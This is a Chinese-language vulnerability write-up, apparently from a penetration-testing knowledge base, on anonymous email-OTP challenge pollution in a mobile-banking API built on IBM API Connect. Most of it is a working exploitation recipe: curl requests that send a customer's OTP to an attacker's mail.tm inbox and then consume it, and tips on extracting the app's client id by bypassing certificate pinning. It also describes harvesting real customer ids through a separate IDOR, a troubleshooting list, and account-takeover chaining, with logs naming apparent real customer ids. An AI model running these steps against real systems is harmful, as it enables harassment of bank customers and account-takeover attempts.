# 移动银行 BFF /mensajes/verificar/otp：匿名完成真实客户的邮箱 OTP 校验（OTP challenge pollution / 伪造邮箱归属）

> 本条是「匿名发码」（同 BFF `POST .../mensajes/verificar/mail`，条目 `ibm-apic-mobile-bff-mensajes-verificar-mail-unauth-otp-email`）的**利用升级**。
> 那条只能证明「以银行名义向任意邮箱发码 + 无会话门」；本条证明**可以把码校验过去，且对象是真实客户 persona**，危害从品牌滥用升级为「伪造邮箱归属」，是改邮箱→找回口令接管链的前段。
> 2026-11-12 第三轮复核（finding_id=1054）补充两处定标：**挑战键 = id_persona + medio**（跨 persona、跨通道均被 422 拒），以及**核销后在被测 persona 上未见可读验证态变化**（见 §8，引用影响面时以 §8 为准）。

## 1. 结论 / 适用面

```
POST /<org>/<catalog>/public/canales-individuos/mobile-individuos/v1.0/mensajes/verificar/mail
POST /<org>/<catalog>/public/canales-individuos/mobile-individuos/v1.0/mensajes/verificar/otp
```

- 两个端点都不过用户会话校验：`authorization: Bearer null`、`sessionid` 为空即可；
- `verificar/mail` 的**收件人取自请求体** `correo_electronico`，与 `id_persona` 登记的邮箱无关；
- `verificar/otp` 的**挑战键完全由请求方传入的 `id_persona` + `medio` 组成**，不校验提交者是否就是该 persona，也不校验码发往哪个邮箱；
- 因此：**对任意 `id_persona` 发码 → 码落到攻击者邮箱 → 以同一 `id_persona`+`medio=EMAIL` 提交校验 → `201 {"estado_validacion":"UTILIZADO"}`**，即匿名方可为任意 persona 置位并消费一条邮箱 OTP 挑战。
- 这是**匿名**的：不需要注册、登录、Cookie、JWT、client secret。

危害：跨主体 OTP 挑战污染（可为任意 persona 创建并核销在途邮箱验证挑战），后续任何以该挑战记录为信任锚的流程（注册验证环、改绑邮箱、找回口令的通知触发）都可能被带偏。注意消费面 `PATCH .../individuo/datos-contacto` 仍要用户 JWT（实测 401），改密端点 `PUT .../individuo/clave-doble-factor` 也不接受这条流的 OTP（实测 422，两套校验库隔离），且第三轮复核未观察到 persona 级可读验证态变化，所以**单独本条不能直接接管账户**，需要与任一会话获取手段串联。

## 2. 前置条件

1. 目标为 IBM APIC 数据面：`https://<api-host>/<org>/<catalog>/public/...`，公网可达。
2. 一个有效 `X-IBM-Client-Id`（uuid4 形态）。获取：App 运行时抓包（AVD + frida 去 pin + mitmdump）最快；或 `strings -a apk/lib/*/libapp.so | grep -i ibm`。**不需要** `X-IBM-Client-Secret`。
3. 一个攻击者自控可读信邮箱（`api.mail.tm` 临时邮箱即可）。
4. 一个 `id_persona`（内部客户号）：发码侧对 0/不存在值也受理；要完成核销需该 id 能建立挑战记录。真实 id 可由同 BFF 的 `GET .../individuo/datos-contacto?id_persona=<n>` 未授权 IDOR（见 `ibm-apic-mobile-bff-datos-contacto-idpersona-unauth-idor-pii`）或其它编号枚举获得。
5. 客户端头沿用同一 App 抓包值：`x-canal: MOBI`、`x-usuario: <形如 GSCORP/SM12345>`、`app-version: <版本>`、`authorization: Bearer null`、`sessionid: `（空）。
6. 发请求必须 `curl --noproxy '*'`（或 Python `trust_env=False`），否则代理页会造成假响应；限速 ≥3.5s/请求。

## 3. 复现步骤

### 3.1 对目标 persona 发码，收件人指定为攻击者邮箱

```bash
curl -sS --noproxy '*' -i \
  -X POST 'https://<API_HOST>/<org>/<catalog>/public/canales-individuos/mobile-individuos/v1.0/mensajes/verificar/mail' \
  -H 'x-ibm-client-id: <REDACTED_CLIENT_ID>' \
  -H 'x-canal: MOBI' \
  -H 'x-usuario: <抓包值，形如 GSCORP/SM12345>' \
  -H 'app-version: <抓包版本，如 1.09.73>' \
  -H 'authorization: Bearer null' \
  -H 'sessionid: ' \
  -H 'content-type: application/json' \
  --data '{"correo_electronico":"<自控邮箱>","id_persona":<目标 persona>}'
```

期望：

```
HTTP/1.1 201 Created
{"id_mensaje":577530104,"estado":"PENDIENTE_ENVIO"}
```

### 3.2 在攻击者邮箱里取 6 位码

```bash
curl -sS --noproxy '*' -X POST https://api.mail.tm/accounts \
  -H 'content-type: application/json' \
  --data '{"address":"<自控邮箱>","password":"<随机口令>"}'
curl -sS --noproxy '*' -X POST https://api.mail.tm/token \
  -H 'content-type: application/json' \
  --data '{"address":"<自控邮箱>","password":"<随机口令>"}'
curl -sS --noproxy '*' https://api.mail.tm/messages \
  -H "authorization: Bearer <mail.tm token>"
```

命中现象（约 30–40s 后到达）：

```
From: no-reply@<银行域名>
Subject: Tu código de validación
正文: 6 位数字码，例如 957142
```

收件人是请求体里指定的邮箱，发件人是银行官方域名 → 收件人确实取自 body。

### 3.3 用该码对同一 id_persona 提交校验

```bash
curl -sS --noproxy '*' -i \
  -X POST 'https://<API_HOST>/<org>/<catalog>/public/canales-individuos/mobile-individuos/v1.0/mensajes/verificar/otp' \
  -H 'x-ibm-client-id: <REDACTED_CLIENT_ID>' \
  -H 'x-canal: MOBI' \
  -H 'x-usuario: <抓包值>' \
  -H 'app-version: <抓包版本>' \
  -H 'authorization: Bearer null' \
  -H 'sessionid: ' \
  -H 'content-type: application/json' \
  --data '{"token_otp":"957142","id_persona":<同一 id_persona>,"medio":"EMAIL"}'
```

命中回显（关键判据）：

```
HTTP/1.1 201 Created
{"estado_validacion":"UTILIZADO"}
```

### 3.4 负控一：假码被拒（证明校验为真，不是 fail-open）

```
POST .../mensajes/verificar/otp  {"token_otp":"000000","id_persona":<同一 id>,"medio":"EMAIL"}
→ HTTP 500 GENERIC_ERROR，errores[0].origen = UnprocessableEntity

随后对同一 id 提交刚收到的真码 → 201 {"estado_validacion":"UTILIZADO"}
```

### 3.5 负控二：挑战键含 id_persona（排除「码复用/通用码」误判）

拿 A 的码去校验 B：

```
POST .../mensajes/verificar/otp  {"token_otp":"<A 的码>","id_persona":<B>,"medio":"EMAIL"}
→ HTTP 500 {"errores":[{"origen":"UnprocessableEntity","detalle":"422 Error"}]}
```

同一个码对 A 校验 → `201 UTILIZADO`。

### 3.6 负控三：挑战键含 medio（跨通道不可核销）

```
POST .../mensajes/verificar/otp  {"token_otp":"<EMAIL 真码>","id_persona":<同一 id>,"medio":"SMS"}
→ HTTP 500 {"errores":[{"origen":"UnprocessableEntity","detalle":"422 Error"}]}
```

### 3.7 消费面现状（为什么说仍是「链的前段」）

改绑联系方式（要用户 JWT）：

```bash
curl -sS --noproxy '*' -i -X PATCH \
  'https://<API_HOST>/<org>/<catalog>/public/canales-individuos/mobile-individuos/v1.0/individuo/datos-contacto' \
  -H 'x-ibm-client-id: <REDACTED_CLIENT_ID>' -H 'x-canal: MOBI' \
  -H 'x-usuario: <抓包值>' -H 'app-version: <抓包版本>' \
  -H 'authorization: Bearer null' -H 'sessionid: ' \
  -H 'content-type: application/json' \
  --data '{"id_persona":0,"correo_electronico":"a@b.c"}'
```

期望：

```
HTTP/1.1 401 Unauthorized
{"message":"El token ha expirado o no es válido (/v1.0/individuo/datos-contacto)"}
```

同路径 PUT/POST → 405。

改密（OTP 库隔离）：

```
PUT .../v1.0/individuo/clave-doble-factor
{"id_persona":<同 id>,"nueva_contrasenna":"Tt123456!","doble_factor":{"medio":"EMAIL","token_otp":"<verificar/mail 收到的真码>"}}
→ HTTP 422 {"error":"DOUBLE_FACTOR_REQUIRED"/"La clave SMS/EMAIL ingresada es inválida"}
```

与编造码 `000000` 的响应逐字段同构 → messages 流的 OTP 与 clave-doble-factor 的校验库隔离（详见负面条目 `ibm-apic-mobile-bff-clave-doble-factor-messages-otp-not-acce`）。

即：OTP 挑战记录确被匿名置位并消费，但**改绑联系人/改密这两步另有门**，匿名到此为止。拿到任一会话（同一 BFF/集团其它系统的会话获取手段）后，才可能完成「改绑攻击者邮箱 → 走找回口令 → 接管」。

## 4. 字段契约（2026-11-12 补测）

| 请求体 | 回显 | 含义 |
|---|---|---|
| `{"token_otp":"972723","id_persona":<n>,"medio":"EMAIL"}` | 201 `{"estado_validacion":"UTILIZADO"}` | 正确契约 |
| `{"tokenOTP":"972723",...}` / `{"tokenOtp":"972723",...}` | 400 `ARGUMENT_NOT_VALID`（提示 `NotBlank tokenOTP`） | 下划线形式才是线上属性名 |
| `{"token_otp":"972723"}` 单独 | 500 `NullPointerException` | 属性名对，但缺 `id_persona`/`medio` 触发 NPE，别误判为「不可利用」 |

## 5. 判据速查

| 现象 | 含义 |
|---|---|
| `verificar/mail` 201 `PENDIENTE_ENVIO` + 自控邮箱实收 6 位码 | 发码侧命中，收件人取自 body |
| `verificar/otp` 201 `{"estado_validacion":"UTILIZADO"}`（与发码同一 id_persona+EMAIL） | **本条核心判据**：匿名置位并消费邮箱 OTP 挑战 |
| 假码 `000000` → 500 `GENERIC_ERROR` / `origen=UnprocessableEntity` | 校验为真，非 fail-open（负控一） |
| 正确码换 id_persona → 500 `UnprocessableEntity / 422 Error` | 挑战键含 id_persona（负控二） |
| 正确码换 medio=SMS → 500 `UnprocessableEntity / 422 Error` | 挑战键含 medio（负控三） |
| `{"token_otp":..}` 单字段 → 500 NullPointerException | 缺 `id_persona`/`medio`，不是漏洞不成立 |
| 核销后回读 persona 的 `usuario_digitalizado` 仍 false | 写入面仅限 OTP 挑战记录，勿宣称「邮箱已验证」已落库 |
| `PATCH individuo/datos-contacto` → 401 `El token ha expirado o no es válido` | 消费面有用户 JWT 门，本条不能单独完成改绑 |
| `PUT individuo/clave-doble-factor` 真码 → 422 `DOUBLE_FACTOR_REQUIRED` | 改密 OTP 库与本流隔离，不能直接改密 |
| 401 / 96B `Invalid client id or secret.` | 未过 APIC 客户端门（缺/错 client-id） |
| 406 / `No están completos todos los headers requeridos` | 已过门，缺渠道/设备头 |
| 96B `API not found for requested URI` | org/catalog/路径写错，不是鉴权拒绝 |

## 6. 常见失败原因

1. **拿不存在的 persona 测核销**（如 0）：`verificar/otp` 恒 500 NPE，会误判为「不可利用」。发码侧 0 可以 201，但核销要有可落库的挑战键。
2. **只做发码不做校验**：只能得到条目 #1049 的「品牌滥用」结论，无法证明挑战可被消费。
3. **不做负控**（假码 000000、换 id_persona、换 medio）：无法排除「码是别人用过的/校验 fail-open/通用码」的误判，结论不硬。
4. **走了系统代理**：假 200/假 401/代理页；必须 `--noproxy '*'`。
5. **只看 201 不看邮箱**：区分不了「真投递」与「受理后上游丢弃」；收件域被拦时换一个邮箱域复测。
6. **缺 `x-canal` / `x-usuario` / `app-version`**：406 头缺失；这些值从同一 App 抓包原样复制。
7. **误把 401/422 当漏洞不成立**：它们只出现在消费面（改联系方式要 JWT、改密走另一套 OTP 库），验证面本身是 201。
8. **把 500 当内层 422 以外的错误**：核销失败统一包成 500 `GENERIC_ERROR`，真实原因看 `errores[0].origen`/`detalle`（UnprocessableEntity / "422 Error"）。

## 7. 边界与红线

- 验证阶段对**自控邮箱**收码，只对**单个**目标 persona 做最小化验证；不要对真实客户批量发码/批量校验（会造成客户邮箱收到骚扰邮件与状态异常）。
- 本条证明的是「任意 persona 的邮箱 OTP 挑战可被匿名方置位并消费」，**不等于**已完成账户接管，也不等于 persona 级「邮箱已验证」状态已落库（见 §8）；对外定级时把消费面 401 / 改密 422 / 无可读状态变化的现状一并说明。
- 证伪条件：若「同一 id_persona 发码 + 攻击者邮箱收码」后 `verificar/otp` 不返回 `UTILIZADO`（或假码也能返回 `UTILIZADO`），或该 `UTILIZADO` 状态不被任何下游流程当作邮箱归属/验证凭据，则本条不成立。

## 8. 第三轮复核补充（2026-11-12 17:31–17:34 UTC，finding_id=1054，severity=medium）

环境：ARTEX 执行机 curl --noproxy '*' 直连，Chrome131 UA，限速 ≥3.5s；原始回显落 `/opt/artex/data/tasks/3/i35948/{M1,X1..X6}.body`、`s4.log`、`s6.log`、`codes4.json`。

| 步骤 | 请求 | 回显 | 结论 |
|---|---|---|---|
| M1 发码 | `POST .../v1.0/mensajes/verificar/mail` `{"id_persona":12416431,"correo_electronico":"<自控邮箱>"}` | 201 `{"id_mensaje":577530104,"estado":"PENDIENTE_ENVIO"}`；17:31:57 自控邮箱实收 no-reply 「Tu código de validación」码 `957142` | 挑战按**请求方传入的 id_persona** 落库，匿名成立 |
| X1 错码 | `{"token_otp":"000000","id_persona":12416431,"medio":"EMAIL"}` | 500 `{"codigo":"GENERIC_ERROR","errores":[{"origen":"UnprocessableEntity","detalle":"422 Error"}]}` | 校验为真，非通配 |
| X2 跨 persona | `{"token_otp":"957142","id_persona":12416430,"medio":"EMAIL"}` | 500(内层 422) | 键含 id_persona，A 的码不能核销 B |
| X4 正控 | `{"token_otp":"957142","id_persona":12416431,"medio":"EMAIL"}` | **201 `{"estado_validacion":"UTILIZADO"}`** | 匿名方可置位并消费自选 id_persona 的邮箱 OTP 挑战 |
| X5 跨通道 | `{"token_otp":"957142","id_persona":12416431,"medio":"SMS"}` | 500(内层 422) | 键含 medio |
| X6 状态回读 | `GET .../v1.0/individuo?numero_documento=99999999&tipo_documento_id=4` | 200 `id_persona=12416431`、`usuario_digitalizado=false` | **核销后未见任何可读验证态变化** |

要点：

- 挑战键 = `id_persona` + `medio`；**不是**跨 persona / 跨通道的通用码。
- 影响面收敛：本轮「UTILIZADO」只证明挑战记录被消费，未观察到 persona 级 email 验证态落库；主要风险是该原语可用于污染任意 persona 的在途邮箱验证挑战、干扰/占位下游注册验证环。定级 medium（相对 §1 的归属伪造叙事更保守），对外引用时以本节观测为准。
- 若后续在消费面（注册完成、改绑、找回口令）观测到该 `UTILIZADO` 被采信，再升级定级并补测。